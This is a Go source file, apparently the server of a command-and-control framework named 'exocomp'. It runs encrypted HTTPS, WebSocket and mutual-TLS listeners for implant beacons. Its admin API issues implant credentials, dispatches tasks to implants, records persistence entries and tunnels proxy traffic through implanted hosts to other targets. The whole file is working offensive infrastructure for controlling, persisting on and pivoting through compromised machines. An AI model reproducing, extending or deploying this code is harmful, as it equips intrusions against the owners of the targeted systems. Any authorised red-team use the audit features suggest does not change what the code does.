package c2

import "exocomp/schemas"
import "exocomp/types"
import utils_c2_protocol "exocomp/utils/c2/protocol"
import "context"
import "crypto/rand"
import "crypto/tls"
import "crypto/x509"
import "encoding/base64"
import "encoding/hex"
import "encoding/json"
import "encoding/pem"
import "fmt"
import "io"
import "net"
import "net/http"
import "os"
import "path/filepath"
import "slices"
import "sort"
import "strconv"
import "strings"
import "sync"
import "time"

import "github.com/cookiengineer/gows"
import "golang.org/x/crypto/acme"
import "golang.org/x/crypto/acme/autocert"

type Server struct {
	Store         *Store
	Crypto        *utils_c2_protocol.Crypto
	mutex         *sync.Mutex
	state         types.C2State
	secrets       map[string]types.C2ImplantSecret
	adminListener net.Listener
	adminServer   *http.Server
	adminURL      string
	listeners     map[string]*listenerRuntime
	streams       map[string]*proxyStream
	pending       map[string][]streamMessage
}

type listenerRuntime struct {
	httpServer  *http.Server
	netListener net.Listener
	gowsServer  *gows.Server
	tlsConfig   *tls.Config
}

type proxyStream struct {
	ID        string
	ImplantID string
	Target    string
	Agent     string
	inbound   chan []byte
	closed    chan struct{}
	once      *sync.Once
}

type implantMessage struct {
	Type         string               `json:"type"`
	ImplantID    string               `json:"implant_id"`
	Token        string               `json:"token"`
	Hostname     string               `json:"hostname,omitempty"`
	OS           string               `json:"os,omitempty"`
	Arch         string               `json:"arch,omitempty"`
	User         string               `json:"user,omitempty"`
	InstallPath  string               `json:"install_path,omitempty"`
	Results      []implantTaskResult  `json:"results,omitempty"`
	StreamEvents []implantStreamEvent `json:"stream_events,omitempty"`
}

type implantTaskResult struct {
	ID     string `json:"id"`
	Status string `json:"status"`
	Result string `json:"result,omitempty"`
	Error  string `json:"error,omitempty"`
}

type implantStreamEvent struct {
	Type  string `json:"type"`
	ID    string `json:"id"`
	Data  string `json:"data,omitempty"`
	Error string `json:"error,omitempty"`
}

type taskDispatch struct {
	ID        string         `json:"id"`
	Method    string         `json:"method"`
	Arguments map[string]any `json:"arguments"`
}

type streamMessage struct {
	Type   string `json:"type"`
	ID     string `json:"id"`
	Target string `json:"target,omitempty"`
	Data   string `json:"data,omitempty"`
	Error  string `json:"error,omitempty"`
}

type pollResponse struct {
	Tasks   []taskDispatch  `json:"tasks"`
	Streams []streamMessage `json:"streams"`
}

func NewServer(playground string) (*Server, error) {

	store := NewStore(playground)
	err0 := store.EnsureDirectories()

	if err0 == nil {

		crypto, err1 := store.EnsureServerCrypto()

		if err1 == nil {

			state, err2 := store.LoadState()

			if err2 == nil {

				secrets, err3 := store.LoadSecrets()

				if err3 == nil {

					server := &Server{
						Store:     store,
						Crypto:    crypto,
						mutex:     &sync.Mutex{},
						state:     state,
						secrets:   secrets,
						listeners: make(map[string]*listenerRuntime),
						streams:   make(map[string]*proxyStream),
						pending:   make(map[string][]streamMessage),
					}

					_, _ = store.EnsureAdminToken()
					_, _ = store.EnsureAdminCert()
					_, _ = store.EnsureClientCA()
					return server, nil

				} else {
					return nil, err3
				}

			} else {
				return nil, err2
			}

		} else {
			return nil, err1
		}

	} else {
		return nil, err0
	}

}

func (server *Server) Start() error {

	return server.StartAdmin("127.0.0.1:0")

}

func (server *Server) StartAdmin(address string) error {

	certificate, err0 := server.Store.EnsureAdminCert()

	if err0 == nil {

		raw_listener, err1 := net.Listen("tcp", address)

		if err1 == nil {

			tls_config := &tls.Config{
				Certificates: []tls.Certificate{certificate},
				MinVersion:   tls.VersionTLS13,
			}

			tls_listener := tls.NewListener(raw_listener, tls_config)
			mux := http.NewServeMux()
			mux.HandleFunc("/api/", server.handleAdmin)
			http_server := &http.Server{
				Handler:           mux,
				ReadHeaderTimeout: 10 * time.Second,
			}

			server.adminListener = tls_listener
			server.adminServer = http_server
			host, port, err_split := net.SplitHostPort(raw_listener.Addr().String())

			if err_split == nil {

				if host == "::1" || host == "[::1]" {
					host = "127.0.0.1"
				}

				server.adminURL = fmt.Sprintf("https://%s", net.JoinHostPort(host, port))
				_ = server.Store.WriteAdminURL(server.adminURL)

			} else {
				return fmt.Errorf("c2.Server.StartAdmin: Cannot resolve admin address.")
			}

			go func() {
				_ = http_server.Serve(tls_listener)
			}()

			return nil

		} else {
			return fmt.Errorf("c2.Server.StartAdmin: Cannot bind admin listener.")
		}

	} else {
		return err0
	}

}

func (server *Server) Stop() {

	server.mutex.Lock()
	runtimes := make([]*listenerRuntime, 0, len(server.listeners))

	for id, runtime := range server.listeners {

		runtimes = append(runtimes, runtime)
		delete(server.listeners, id)

	}

	server.mutex.Unlock()

	for _, runtime := range runtimes {

		if runtime.httpServer != nil {

			ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
			_ = runtime.httpServer.Shutdown(ctx)
			cancel()

		}

		if runtime.gowsServer != nil {
			_ = runtime.gowsServer.Close()
		}

		if runtime.netListener != nil {
			_ = runtime.netListener.Close()
		}

	}

	if server.adminServer != nil {

		ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
		_ = server.adminServer.Shutdown(ctx)
		cancel()

	}

	if server.adminListener != nil {
		_ = server.adminListener.Close()
	}

}

func (server *Server) ResumeListeners() error {

	server.mutex.Lock()
	listeners := make([]types.C2Listener, 0)

	for _, listener := range server.state.Listeners {

		if listener.Status == "running" {
			listeners = append(listeners, listener)
		}

	}

	server.mutex.Unlock()

	for _, listener := range listeners {

		if _, err := server.StartListener(listener); err != nil {
			return err
		}

	}

	return nil

}

func (server *Server) AdminHandler() http.Handler {

	mux := http.NewServeMux()
	mux.HandleFunc("/api/", server.handleAdmin)
	return mux

}

func (server *Server) handleAdmin(response http.ResponseWriter, request *http.Request) {

	if request.Method != http.MethodPost {

		http.Error(response, "Method not allowed", http.StatusMethodNotAllowed)
		return

	}

	token, err0 := server.Store.EnsureAdminToken()

	if err0 == nil && request.Header.Get("Authorization") == "Bearer "+token {

		body, err1 := io.ReadAll(io.LimitReader(request.Body, 16*1024*1024))

		if err1 == nil {

			payload := make(map[string]any)

			if len(body) > 0 {
				_ = json.Unmarshal(body, &payload)
			}

			result, err2 := server.dispatchAdmin(request.URL.Path, payload)

			if err2 == nil {

				buffer, err3 := json.Marshal(result)

				if err3 == nil {

					response.Header().Set("Content-Type", "application/json")
					_, _ = response.Write(buffer)

				} else {
					http.Error(response, "Cannot serialize response", http.StatusInternalServerError)
				}

			} else {
				http.Error(response, err2.Error(), http.StatusBadRequest)
			}

		} else {
			http.Error(response, "Cannot read request", http.StatusBadRequest)
		}

	} else {
		http.Error(response, "Unauthorized", http.StatusUnauthorized)
	}

}

func (server *Server) dispatchAdmin(path string, payload map[string]any) (any, error) {

	switch path {

	case "/api/status":
		return server.Status(), nil

	case "/api/listeners/start":
		return server.StartListenerFromMap(payload)

	case "/api/listeners/stop":
		return server.StopListenerFromMap(payload)

	case "/api/listeners/list":
		return server.ListListeners(), nil

	case "/api/implants/create":
		return server.CreateImplantFromMap(payload)

	case "/api/implants/list":
		return server.ListImplants(), nil

	case "/api/tasks/create":
		return server.CreateTaskFromMap(payload)

	case "/api/tasks/get":
		return server.GetTaskFromMap(payload)

	case "/api/tasks/list":
		return server.ListTasks(), nil

	case "/api/tasks/cancel":
		return server.CancelTaskFromMap(payload)

	case "/api/audit/list":
		return server.ListAudit(), nil

	case "/api/persistence/list":
		return server.ListPersistence(), nil

	case "/api/proxy/open":
		return server.OpenProxyFromMap(payload)

	case "/api/proxy/data":
		return server.ProxyDataFromMap(payload)

	case "/api/proxy/read":
		return server.ProxyReadFromMap(payload)

	case "/api/proxy/close":
		return server.CloseProxyFromMap(payload)

	default:
		return nil, fmt.Errorf("c2.Server.DispatchAdmin: Unknown admin endpoint.")

	}

}

func (server *Server) Status() map[string]any {

	server.mutex.Lock()
	defer server.mutex.Unlock()

	return map[string]any{
		"admin_url": server.adminURL,
		"implants":  len(server.state.Implants),
		"active":    server.countActiveLocked(),
		"listeners": len(server.state.Listeners),
		"tasks":     len(server.state.Tasks),
	}

}

func (server *Server) countActiveLocked() int {

	count := 0

	for _, implant := range server.state.Implants {

		if implant.Status == "active" {
			count = count + 1
		}

	}

	return count

}

func (server *Server) StartListenerFromMap(payload map[string]any) (types.C2Listener, error) {

	buffer, _ := json.Marshal(payload)
	listener := types.C2Listener{}
	_ = json.Unmarshal(buffer, &listener)
	return server.StartListener(listener)

}

func (server *Server) StartListener(listener types.C2Listener) (types.C2Listener, error) {

	transport := strings.ToLower(strings.TrimSpace(listener.Transport))

	if transport == "" {
		transport = "https"
	}

	if transport != "https" && transport != "wss" && transport != "mtls" {
		return types.C2Listener{}, fmt.Errorf("c2.Server.StartListener: Unsupported transport \"%s\".", transport)
	} else {

		if listener.Bind == "" {
			listener.Bind = "127.0.0.1"
		}

		if listener.Path == "" {
			listener.Path = "/api/c2/beacon"
		}

		if listener.Port < 0 || listener.Port > 65535 {
			return types.C2Listener{}, fmt.Errorf("c2.Server.StartListener: Invalid port.")
		} else {

			if listener.ID == "" {
				listener.ID = NewID("lst")
			}

			if listener.Name == "" {
				listener.Name = listener.ID
			}

			listener.Transport = transport
			listener.CreatedAt = schemas.NewDatetime()

			tls_config, err0 := server.listenerTLSConfig(listener)

			if err0 == nil {

				raw_listener, err1 := net.Listen("tcp", net.JoinHostPort(listener.Bind, strconv.Itoa(listener.Port)))

				if err1 == nil {

					host, port, _ := net.SplitHostPort(raw_listener.Addr().String())
					port_number, _ := strconv.Atoi(port)
					listener.Port = port_number
					domain := listener.Domain

					if domain == "" {
						domain = host
					}

					if domain == "" || domain == "0.0.0.0" || domain == "::" {
						domain = "127.0.0.1"
					}

					if transport == "wss" {
						listener.URL = fmt.Sprintf("wss://%s%s", net.JoinHostPort(domain, strconv.Itoa(port_number)), listener.Path)
					} else {
						listener.URL = fmt.Sprintf("https://%s%s", net.JoinHostPort(domain, strconv.Itoa(port_number)), listener.Path)
					}

					runtime := &listenerRuntime{netListener: raw_listener, tlsConfig: tls_config}
					tls_listener := tls.NewListener(raw_listener, tls_config)

					if transport == "wss" {

						gows_server := &gows.Server{
							Handler: func(websocket *gows.WebSocket) {

								websocket.OnMessage = func(message []byte) {

									envelope, err_env := server.handleImplantBytes(listener.ID, message)

									if err_env == nil {

										buffer, err_json := json.Marshal(envelope)

										if err_json == nil {
											_ = websocket.Send(buffer)
										}

									}

								}

							},
						}

						runtime.gowsServer = gows_server
						go func() {
							_ = gows_server.Serve(tls_listener)
						}()

					} else {

						mux := http.NewServeMux()
						mux.HandleFunc("/", func(response http.ResponseWriter, request *http.Request) {

							if request.Method != http.MethodPost {

								http.Error(response, "Method not allowed", http.StatusMethodNotAllowed)
								return

							}

							body, err_read := io.ReadAll(io.LimitReader(request.Body, 16*1024*1024))

							if err_read == nil {

								envelope, err_env := server.handleImplantBytes(listener.ID, body)

								if err_env == nil {

									buffer, err_json := json.Marshal(envelope)

									if err_json == nil {

										response.Header().Set("Content-Type", "application/json")
										_, _ = response.Write(buffer)

									} else {
										http.Error(response, "Internal error", http.StatusInternalServerError)
									}

								} else {
									http.Error(response, "Invalid request", http.StatusBadRequest)
								}

							} else {
								http.Error(response, "Invalid request", http.StatusBadRequest)
							}

						})

						http_server := &http.Server{
							Handler:           mux,
							ReadHeaderTimeout: 10 * time.Second,
						}

						runtime.httpServer = http_server
						go func() {
							_ = http_server.Serve(tls_listener)
						}()

					}

					listener.Status = "running"
					server.mutex.Lock()
					server.state.Listeners[listener.ID] = listener
					server.listeners[listener.ID] = runtime
					server.state.Audit = append(server.state.Audit, server.Store.NewAuditEvent("", "", "", "listener.start", "ok", listener.ID))
					_ = server.Store.SaveState(server.state)
					server.mutex.Unlock()
					return listener, nil

				} else {
					return types.C2Listener{}, fmt.Errorf("c2.Server.StartListener: Cannot bind listener.")
				}

			} else {
				return types.C2Listener{}, err0
			}

		}

	}

}

func (server *Server) listenerTLSConfig(listener types.C2Listener) (*tls.Config, error) {

	tls_config := &tls.Config{
		MinVersion: tls.VersionTLS13,
	}

	if listener.ACME == true && listener.Domain != "" {

		cache := autocert.DirCache(server.Store.ACMECacheDir())
		manager := &autocert.Manager{
			Prompt:     autocert.AcceptTOS,
			Cache:      cache,
			Email:      listener.ACMEEmail,
			HostPolicy: autocert.HostWhitelist(listener.Domain),
		}

		if listener.ACMEStaging == true {
			manager.Client = &acme.Client{DirectoryURL: "https://acme-staging-v02.api.letsencrypt.org/directory"}
		}

		tls_config.GetCertificate = manager.GetCertificate
		tls_config.NextProtos = []string{"h2", "http/1.1", acme.ALPNProto}

	} else if listener.CertFile != "" && listener.KeyFile != "" {

		certificate, err0 := tls.LoadX509KeyPair(listener.CertFile, listener.KeyFile)

		if err0 == nil {
			tls_config.Certificates = []tls.Certificate{certificate}
		} else {
			return nil, fmt.Errorf("c2.Server.ListenerTLSConfig: Cannot load certificate files.")
		}

	} else {

		cert_pem, key_pem, err0 := server.Store.EnsureListenerCert(listener.ID, listener.Domain)

		if err0 == nil {

			certificate, err1 := tls.X509KeyPair(cert_pem, key_pem)

			if err1 == nil {
				tls_config.Certificates = []tls.Certificate{certificate}
			} else {
				return nil, fmt.Errorf("c2.Server.ListenerTLSConfig: Cannot parse generated certificate.")
			}

		} else {
			return nil, err0
		}

	}

	if listener.Transport == "mtls" {

		ca_pem, err_ca := server.Store.EnsureClientCA()

		if err_ca == nil {

			pool := x509.NewCertPool()

			if pool.AppendCertsFromPEM(ca_pem) == true {

				tls_config.ClientCAs = pool
				tls_config.ClientAuth = tls.RequireAndVerifyClientCert

			} else {
				return nil, fmt.Errorf("c2.Server.ListenerTLSConfig: Invalid client CA.")
			}

		} else {
			return nil, err_ca
		}

	}

	return tls_config, nil

}

func (server *Server) StopListenerFromMap(payload map[string]any) (bool, error) {

	id, _ := payload["id"].(string)
	err := server.StopListener(id)

	if err == nil {
		return true, nil
	} else {
		return false, err
	}

}

func (server *Server) StopListener(id string) error {

	server.mutex.Lock()
	runtime, ok := server.listeners[id]
	server.mutex.Unlock()

	if ok == true {

		if runtime.httpServer != nil {

			ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
			_ = runtime.httpServer.Shutdown(ctx)
			cancel()

		}

		if runtime.gowsServer != nil {
			_ = runtime.gowsServer.Close()
		}

		if runtime.netListener != nil {
			_ = runtime.netListener.Close()
		}

		server.mutex.Lock()
		delete(server.listeners, id)

		if listener, exists := server.state.Listeners[id]; exists == true {

			listener.Status = "stopped"
			server.state.Listeners[id] = listener

		}

		server.state.Audit = append(server.state.Audit, server.Store.NewAuditEvent("", "", "", "listener.stop", "ok", id))
		_ = server.Store.SaveState(server.state)
		server.mutex.Unlock()
		return nil

	} else {
		return fmt.Errorf("c2.Server.StopListener: Listener \"%s\" does not exist.", id)
	}

}

func (server *Server) ListListeners() []types.C2Listener {

	server.mutex.Lock()
	defer server.mutex.Unlock()

	result := make([]types.C2Listener, 0, len(server.state.Listeners))

	for _, listener := range server.state.Listeners {
		result = append(result, listener)
	}

	sort.Slice(result, func(a int, b int) bool {
		return result[a].ID < result[b].ID
	})

	return result

}

func (server *Server) CreateImplantFromMap(payload map[string]any) (map[string]any, error) {

	buffer, _ := json.Marshal(payload)
	request := struct {
		AssetID     string `json:"asset_id"`
		Name        string `json:"name"`
		Label       string `json:"label"`
		InstallPath string `json:"install_path"`
		ListenerID  string `json:"listener_id"`
		Transport   string `json:"transport"`
	}{}

	_ = json.Unmarshal(buffer, &request)

	if types.IsAssetID(request.AssetID) == false {
		return nil, fmt.Errorf("c2.Server.CreateImplant: Invalid asset ID.")
	} else {

		server.mutex.Lock()
		listener, ok := server.state.Listeners[request.ListenerID]

		if ok == false {

			server.mutex.Unlock()
			return nil, fmt.Errorf("c2.Server.CreateImplant: Listener does not exist.")

		} else {

			transport := listener.Transport

			if request.Transport != "" {
				transport = request.Transport
			}

			server.mutex.Unlock()

			implant_id := NewID("imp")
			token_bytes := make([]byte, 32)
			_, err_rand := rand.Read(token_bytes)

			if err_rand == nil {

				token := hex.EncodeToString(token_bytes)
				secret := types.C2ImplantSecret{
					ImplantID: implant_id,
					Token:     token,
					Transport: transport,
				}

				cert_pem := ""
				key_pem := ""
				ca_pem := ""

				if transport == "mtls" {

					cert_pem, key_pem, ca_pem, _ = server.Store.SignClientCert(implant_id)
					secret.ClientCert = cert_pem
					secret.ClientKey = key_pem
					secret.CACert = ca_pem

				}

				now := schemas.NewDatetime()
				implant := types.C2Implant{
					ID:          implant_id,
					AssetID:     request.AssetID,
					Name:        request.Name,
					Transport:   transport,
					Status:      "inactive",
					Label:       request.Label,
					InstallPath: request.InstallPath,
					FirstSeen:   now,
					LastSeen:    now,
					CreatedAt:   now,
				}

				if implant.Name == "" {
					implant.Name = implant_id
				}

				server.mutex.Lock()
				server.state.Implants[implant.ID] = implant
				server.secrets[implant.ID] = secret
				server.state.Audit = append(server.state.Audit, server.Store.NewAuditEvent("", request.AssetID, implant.ID, "implant.create", "ok", request.ListenerID))
				_ = server.Store.SaveState(server.state)
				_ = server.Store.SaveSecrets(server.secrets)
				server.mutex.Unlock()

				server_cert := ""
				server.mutex.Lock()

				if runtime, exists := server.listeners[request.ListenerID]; exists == true && runtime.tlsConfig != nil && len(runtime.tlsConfig.Certificates) > 0 && len(runtime.tlsConfig.Certificates[0].Certificate) > 0 {
					server_cert = string(pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: runtime.tlsConfig.Certificates[0].Certificate[0]}))
				}

				server.mutex.Unlock()

				spec := types.C2BuildSpec{
					ImplantID:       implant.ID,
					AssetID:         request.AssetID,
					Token:           secret.Token,
					ServerPublicKey: server.Crypto.PublicKeyString(),
					Transport:       transport,
					ServerCert:      server_cert,
					ClientCert:      secret.ClientCert,
					ClientKey:       secret.ClientKey,
					CACert:          secret.CACert,
				}

				return map[string]any{
					"implant":  implant,
					"spec":     spec,
					"listener": listener,
				}, nil

			} else {
				return nil, fmt.Errorf("c2.Server.CreateImplant: Cannot generate token.")
			}

		}

	}

}

func (server *Server) ListImplants() []types.C2Implant {

	server.mutex.Lock()
	defer server.mutex.Unlock()

	result := make([]types.C2Implant, 0, len(server.state.Implants))

	for _, implant := range server.state.Implants {

		if implant.Status == "active" && time.Since(implant.LastSeen.Time) > 2*time.Minute {

			implant.Status = "inactive"
			server.state.Implants[implant.ID] = implant

		}

		result = append(result, implant)

	}

	sort.Slice(result, func(a int, b int) bool {
		return result[a].ID < result[b].ID
	})

	return result

}

func (server *Server) CreateTaskFromMap(payload map[string]any) (types.C2Task, error) {

	buffer, _ := json.Marshal(payload)
	request := struct {
		ImplantID   string         `json:"implant_id"`
		Method      string         `json:"method"`
		Arguments   map[string]any `json:"arguments"`
		RequestedBy string         `json:"requested_by"`
	}{}

	_ = json.Unmarshal(buffer, &request)

	server.mutex.Lock()
	defer server.mutex.Unlock()

	implant, ok := server.state.Implants[request.ImplantID]

	if ok == false {
		return types.C2Task{}, fmt.Errorf("c2.Server.CreateTask: Implant does not exist.")
	} else {

		if request.Method == "" {
			return types.C2Task{}, fmt.Errorf("c2.Server.CreateTask: Method is empty.")
		} else {

			if request.Arguments == nil {
				request.Arguments = make(map[string]any)
			}

			now := schemas.NewDatetime()
			task := types.C2Task{
				ID:          NewID("tsk"),
				ImplantID:   implant.ID,
				AssetID:     implant.AssetID,
				Method:      request.Method,
				Arguments:   request.Arguments,
				Status:      "pending",
				RequestedBy: request.RequestedBy,
				CreatedAt:   now,
			}

			server.state.Tasks[task.ID] = task
			implant.LastTaskID = task.ID
			server.state.Implants[implant.ID] = implant
			server.state.Audit = append(server.state.Audit, server.Store.NewAuditEvent(request.RequestedBy, implant.AssetID, implant.ID, "task.create:"+request.Method, "ok", task.ID))
			_ = server.Store.SaveState(server.state)
			return task, nil

		}
	}

}

func (server *Server) GetTaskFromMap(payload map[string]any) (types.C2Task, error) {

	id, _ := payload["id"].(string)

	server.mutex.Lock()
	defer server.mutex.Unlock()

	task, ok := server.state.Tasks[id]

	if ok == true {
		return task, nil
	} else {
		return types.C2Task{}, fmt.Errorf("c2.Server.GetTask: Task \"%s\" does not exist.", id)
	}

}

func (server *Server) ListTasks() []types.C2Task {

	server.mutex.Lock()
	defer server.mutex.Unlock()

	result := make([]types.C2Task, 0, len(server.state.Tasks))

	for _, task := range server.state.Tasks {
		result = append(result, task)
	}

	sort.Slice(result, func(a int, b int) bool {
		return result[a].CreatedAt.Time.After(result[b].CreatedAt.Time)
	})

	return result

}

func (server *Server) CancelTaskFromMap(payload map[string]any) (types.C2Task, error) {

	id, _ := payload["id"].(string)
	server.mutex.Lock()
	defer server.mutex.Unlock()
	task, ok := server.state.Tasks[id]

	if ok == true {

		if task.Status == "pending" || task.Status == "running" {

			task.Status = "cancelled"
			task.FinishedAt = schemas.NewDatetime()
			server.state.Tasks[id] = task
			_ = server.Store.SaveState(server.state)
			return task, nil

		} else {
			return task, nil
		}

	} else {
		return types.C2Task{}, fmt.Errorf("c2.Server.CancelTask: Task \"%s\" does not exist.", id)
	}

}

func (server *Server) ListAudit() []types.C2AuditEvent {

	server.mutex.Lock()
	defer server.mutex.Unlock()

	result := make([]types.C2AuditEvent, len(server.state.Audit))
	copy(result, server.state.Audit)

	sort.Slice(result, func(a int, b int) bool {
		return result[a].Time.Time.After(result[b].Time.Time)
	})

	if len(result) > 200 {
		result = result[0:200]
	}

	return result

}

func (server *Server) ListPersistence() []types.C2PersistenceEntry {

	server.mutex.Lock()
	defer server.mutex.Unlock()

	result := make([]types.C2PersistenceEntry, 0, len(server.state.Persistence))

	for _, entry := range server.state.Persistence {
		result = append(result, entry)
	}

	sort.Slice(result, func(a int, b int) bool {
		return result[a].CreatedAt.Time.After(result[b].CreatedAt.Time)
	})

	return result

}

func (server *Server) handleImplantBytes(listener_id string, body []byte) (utils_c2_protocol.Envelope, error) {

	envelope := utils_c2_protocol.Envelope{}
	err0 := json.Unmarshal(body, &envelope)

	if err0 == nil {

		plaintext, err1 := server.Crypto.Open(envelope)

		if err1 == nil {

			message := implantMessage{}
			err2 := json.Unmarshal(plaintext, &message)

			if err2 == nil {

				response, err3 := server.processImplantMessage(listener_id, message)

				if err3 == nil {

					buffer, err4 := json.Marshal(response)

					if err4 == nil {

						response_envelope, err5 := server.Crypto.Seal(buffer, envelope.PublicKey)

						if err5 == nil {
							return response_envelope, nil
						} else {
							return utils_c2_protocol.Envelope{}, err5
						}

					} else {
						return utils_c2_protocol.Envelope{}, fmt.Errorf("c2.Server.HandleImplant: Cannot serialize response.")
					}

				} else {
					return utils_c2_protocol.Envelope{}, err3
				}

			} else {
				return utils_c2_protocol.Envelope{}, fmt.Errorf("c2.Server.HandleImplant: Invalid implant message.")
			}

		} else {
			return utils_c2_protocol.Envelope{}, err1
		}

	} else {
		return utils_c2_protocol.Envelope{}, fmt.Errorf("c2.Server.HandleImplant: Invalid envelope.")
	}

}

func (server *Server) processImplantMessage(listener_id string, message implantMessage) (pollResponse, error) {

	server.mutex.Lock()
	defer server.mutex.Unlock()

	secret, ok := server.secrets[message.ImplantID]

	if ok == false || secret.Token != message.Token {
		return pollResponse{}, fmt.Errorf("c2.Server.ProcessImplant: Invalid implant credentials.")
	} else {

		implant, exists := server.state.Implants[message.ImplantID]

		if exists == false {
			return pollResponse{}, fmt.Errorf("c2.Server.ProcessImplant: Implant is not registered.")
		} else {

			now := schemas.NewDatetime()
			implant.Status = "active"
			implant.LastSeen = now

			if message.Hostname != "" {
				implant.Hostname = message.Hostname
			}

			if message.OS != "" {
				implant.OS = message.OS
			}

			if message.Arch != "" {
				implant.Arch = message.Arch
			}

			if message.User != "" {
				implant.User = message.User
			}

			if message.InstallPath != "" {
				implant.InstallPath = message.InstallPath
			}

			server.state.Implants[implant.ID] = implant

			for _, result := range message.Results {

				task, task_ok := server.state.Tasks[result.ID]

				if task_ok == true {

					task.Status = result.Status

					if task.Status == "" {
						task.Status = "done"
					}

					task.Result = result.Result
					task.Error = result.Error
					task.FinishedAt = schemas.NewDatetime()
					server.state.Tasks[result.ID] = task
					server.processTaskOutcomeLocked(task)

				}

			}

			for _, event := range message.StreamEvents {
				server.processStreamEventLocked(event)
			}

			response := pollResponse{
				Tasks:   make([]taskDispatch, 0),
				Streams: make([]streamMessage, 0),
			}

			task_ids := make([]string, 0)

			for id, task := range server.state.Tasks {

				if task.ImplantID == message.ImplantID && task.Status == "pending" {
					task_ids = append(task_ids, id)
				}

			}

			sort.Strings(task_ids)

			for _, id := range task_ids {

				task := server.state.Tasks[id]
				task.Status = "running"
				task.StartedAt = schemas.NewDatetime()
				server.state.Tasks[id] = task
				response.Tasks = append(response.Tasks, taskDispatch{
					ID:        task.ID,
					Method:    task.Method,
					Arguments: task.Arguments,
				})

			}

			if pending, ok := server.pending[message.ImplantID]; ok == true {

				response.Streams = append(response.Streams, pending...)
				delete(server.pending, message.ImplantID)

			}

			_ = server.Store.SaveState(server.state)
			return response, nil

		}

	}

}

func (server *Server) processTaskOutcomeLocked(task types.C2Task) {

	if task.Status != "done" {
		return
	}

	if task.Method == "persist.apply" {

		backend, _ := task.Arguments["backend"].(string)
		name, _ := task.Arguments["name"].(string)
		command, _ := task.Arguments["command"].(string)
		content, _ := task.Arguments["content"].(string)
		path, _ := task.Arguments["path"].(string)
		result := make(map[string]any)

		if json.Unmarshal([]byte(task.Result), &result) == nil {

			if value, ok := result["path"].(string); ok == true && value != "" {
				path = value
			}

			if value, ok := result["backend"].(string); ok == true && value != "" {
				backend = value
			}

			if value, ok := result["name"].(string); ok == true && value != "" {
				name = value
			}

		}

		entry := types.C2PersistenceEntry{
			ID:        NewID("prs"),
			ImplantID: task.ImplantID,
			AssetID:   task.AssetID,
			Backend:   backend,
			Name:      name,
			Path:      path,
			Content:   content + command,
			CreatedAt: schemas.NewDatetime(),
		}
		server.state.Persistence[entry.ID] = entry

	} else if task.Method == "cleanup" || task.Method == "persist.remove" {

		for id, entry := range server.state.Persistence {

			if entry.ImplantID == task.ImplantID {
				delete(server.state.Persistence, id)
			}

		}

	}

}

func (server *Server) processStreamEventLocked(event implantStreamEvent) {

	stream, ok := server.streams[event.ID]

	if ok == false {
		return
	}

	if event.Type == "data" {

		buffer, err0 := base64.StdEncoding.DecodeString(event.Data)

		if err0 == nil {

			select {

			case stream.inbound <- buffer:
			default:

			}

		}

	} else if event.Type == "close" {

		stream.once.Do(func() {
			close(stream.closed)
		})

	}

}

func (server *Server) OpenProxyFromMap(payload map[string]any) (map[string]any, error) {

	implant_id, _ := payload["implant_id"].(string)
	target, _ := payload["target"].(string)
	agent, _ := payload["agent"].(string)

	server.mutex.Lock()
	defer server.mutex.Unlock()

	implant, ok := server.state.Implants[implant_id]

	if ok == false {
		return nil, fmt.Errorf("c2.Server.OpenProxy: Implant does not exist.")
	} else {

		stream_id := NewID("prx")
		stream := &proxyStream{
			ID:        stream_id,
			ImplantID: implant_id,
			Target:    target,
			Agent:     agent,
			inbound:   make(chan []byte, 64),
			closed:    make(chan struct{}),
			once:      &sync.Once{},
		}

		server.streams[stream_id] = stream
		server.pending[implant_id] = append(server.pending[implant_id], streamMessage{
			Type:   "open",
			ID:     stream_id,
			Target: target,
			Data:   agent,
		})

		server.state.Audit = append(server.state.Audit, server.Store.NewAuditEvent(agent, implant.AssetID, implant_id, "proxy.open", "ok", target))
		_ = server.Store.SaveState(server.state)
		return map[string]any{"id": stream_id}, nil

	}

}

func (server *Server) ProxyDataFromMap(payload map[string]any) (bool, error) {

	id, _ := payload["id"].(string)
	data, _ := payload["data"].(string)

	server.mutex.Lock()
	defer server.mutex.Unlock()

	stream, ok := server.streams[id]

	if ok == true {

		server.pending[stream.ImplantID] = append(server.pending[stream.ImplantID], streamMessage{
			Type: "data",
			ID:   id,
			Data: data,
		})
		return true, nil

	} else {
		return false, fmt.Errorf("c2.Server.ProxyData: Stream does not exist.")
	}

}

func (server *Server) ProxyReadFromMap(payload map[string]any) (map[string]any, error) {

	id, _ := payload["id"].(string)
	server.mutex.Lock()
	stream, ok := server.streams[id]
	server.mutex.Unlock()

	if ok == false {
		return nil, fmt.Errorf("c2.Server.ProxyRead: Stream does not exist.")
	} else {

		select {

		case data := <-stream.inbound:
			return map[string]any{
				"data":   base64.StdEncoding.EncodeToString(data),
				"closed": false,
			}, nil

		case <-stream.closed:
			return map[string]any{
				"data":   "",
				"closed": true,
			}, nil

		case <-time.After(15 * time.Second):
			return map[string]any{
				"data":   "",
				"closed": false,
			}, nil

		}

	}

}

func (server *Server) CloseProxyFromMap(payload map[string]any) (bool, error) {

	id, _ := payload["id"].(string)

	server.mutex.Lock()
	defer server.mutex.Unlock()

	stream, ok := server.streams[id]

	if ok == true {

		stream.once.Do(func() {
			close(stream.closed)
		})

		server.pending[stream.ImplantID] = append(server.pending[stream.ImplantID], streamMessage{
			Type: "close",
			ID:   id,
		})

		delete(server.streams, id)
		return true, nil

	} else {
		return false, fmt.Errorf("c2.Server.CloseProxy: Stream does not exist.")
	}

}

func (server *Server) RecordAudit(agent string, asset_id string, implant_id string, method string, outcome string, detail string) {

	server.mutex.Lock()
	defer server.mutex.Unlock()

	server.state.Audit = append(server.state.Audit, server.Store.NewAuditEvent(agent, asset_id, implant_id, method, outcome, detail))

	if len(server.state.Audit) > 2000 {
		server.state.Audit = server.state.Audit[len(server.state.Audit)-2000:]
	}

	_ = server.Store.SaveState(server.state)

}

func (server *Server) ResolveTarget(host string) (string, error) {

	host = strings.TrimSpace(host)

	if host == "" {
		return "", fmt.Errorf("c2.Server.ResolveTarget: Target is empty.")
	} else {

		return host, nil

	}

}

func (server *Server) ListenerAddress(id string) string {

	server.mutex.Lock()
	defer server.mutex.Unlock()

	listener, ok := server.state.Listeners[id]

	if ok == true {
		return listener.URL
	} else {
		return ""
	}

}

func (server *Server) EnsureTemplateDir() string {

	dir := filepath.Join(server.Store.RootDir(), "templates")
	_ = os.MkdirAll(dir, 0700)
	return dir

}

